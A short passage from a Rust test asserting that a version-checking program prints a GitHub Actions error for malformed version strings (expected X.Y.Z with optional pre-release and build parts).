        assert_eq!(
            String::from_utf8_lossy(&out.stdout),
            "::error::invalid version format (expected X.Y.Z with optional -pre and +build parts on a single line, e.g. 0.1.1).\n",
            "{bad:?}"
        );
    }
}
